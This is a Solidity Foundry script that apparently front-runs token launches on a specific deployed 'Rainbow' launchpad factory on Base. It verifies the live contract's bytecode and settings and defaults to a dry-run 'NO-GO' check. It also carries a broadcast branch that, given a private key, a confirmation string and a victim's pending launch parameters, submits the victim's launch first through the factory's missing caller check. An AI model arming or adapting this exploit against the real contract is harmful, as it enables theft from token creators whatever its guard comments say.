// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, bytes32 defaultValue) external returns (bytes32);
    function parseAddress(string calldata value) external pure returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20View { function balanceOf(address) external view returns (uint256); }
interface IRainbowFactory {
    function owner() external view returns (address);
    function POOL_FEE() external view returns (uint24);
    function TICK_SPACING() external view returns (int24);
    function defaultPairToken() external view returns (address);
    function launchRainbowSuperToken(
        string memory name,
        string memory symbol,
        bytes32 merkleroot,
        uint256 supply,
        int24 initialTick,
        bytes32 salt,
        address creator
    ) external returns (address);
    function tokenFeeConfig(address token)
        external view returns (uint16,uint16,uint16,uint16,bool,address,address);
}

/// @title EX-373 Rainbow Token Launchpad creator-fee front-run — guarded script (NO-GO package)
/// @notice The deployed factory still lacks creator==msg.sender binding, but the attack requires a
///         victim's pending launch parameters AND future trading volume. Base has no public pending-tx
///         mempool and the factory has had no launch event since 2025-10-13 (14.5 months). Do NOT
///         broadcast as an income path. Default mode is dry-run preflight only.
///         Broadcast branch requires CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX373_NO_GO, PRIVATE_KEY, and
///         explicit VICTIM_* launch parameters in env.
contract RainbowFrontrun {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;
    address constant FACTORY = 0x48033c4a1c834AA1aEf91ef6FBfa8fD68fb54229;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant OWNER_SAFE = 0xe4aEb08ccef4b9740289d752f3677c59d7536e65;
    bytes32 constant H_FACTORY = 0x27d7da3e3bb7aa7bc2e6b86adfcaa8c6517b1cbbf40e6f3bb7ecd7f69f6e0a8b;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX373_NO_GO");

    receive() external payable {}

    function _log(string memory s) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }
    function _logU(string memory s, uint256 v) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v));
        ok;
    }
    function _logA(string memory s, address a) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string,address)", s, a));
        ok;
    }

    function run() external {
        require(block.chainid == 8453, "ABORT: wrong chain id (want Base 8453)");
        require(keccak256(FACTORY.code) == H_FACTORY, "ABORT: factory bytecode changed");
        require(IRainbowFactory(FACTORY).owner() == OWNER_SAFE, "ABORT: owner changed");
        require(IRainbowFactory(FACTORY).POOL_FEE() == 10000, "ABORT: POOL_FEE changed");
        require(IRainbowFactory(FACTORY).TICK_SPACING() == 200, "ABORT: TICK_SPACING changed");
        require(IRainbowFactory(FACTORY).defaultPairToken() == WETH, "ABORT: pair token changed");
        uint256 wethBal = IERC20View(WETH).balanceOf(FACTORY);
        _logA("PREFLIGHT_factory", FACTORY);
        _logU("PREFLIGHT_factory_weth_balance_wei", wethBal);
        _log("PREFLIGHT_VERDICT: NO-GO - requires victim pending launch; latest launch event 2025-10-13; no public Base mempool.");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0) {
            string memory name = vm.envOr("VICTIM_TOKEN_NAME", string(""));
            string memory symbol = vm.envOr("VICTIM_TOKEN_SYMBOL", string(""));
            string memory creatorHex = vm.envOr("VICTIM_CREATOR", string(""));
            uint256 supply = vm.envOr("VICTIM_TOKEN_SUPPLY", uint256(0));
            uint256 tickRaw = vm.envOr("VICTIM_TOKEN_TICK", uint256(0));
            uint256 saltRaw = vm.envOr("VICTIM_TOKEN_SALT", uint256(0));
            bytes32 merkle = vm.envOr("VICTIM_MERKLE_ROOT", bytes32(0));
            require(bytes(name).length > 0 && bytes(symbol).length > 0 && bytes(creatorHex).length == 42 && supply > 0, "ABORT: missing victim launch params");
            address creator = vm.parseAddress(creatorHex);
            vm.startBroadcast(pk);
            address token = IRainbowFactory(FACTORY).launchRainbowSuperToken(
                name, symbol, merkle, supply, int24(int256(tickRaw)), bytes32(saltRaw), creator
            );
            vm.stopBroadcast();
            (, , , , , , address feeCreator) = IRainbowFactory(FACTORY).tokenFeeConfig(token);
            _logA("BROADCAST_DONE_token", token);
            _logA("BROADCAST_DONE_fee_creator", feeCreator);
        } else {
            _log("DRY_RUN OK: NO transaction broadcast. No victim params supplied; NO-GO stands.");
        }
    }
}
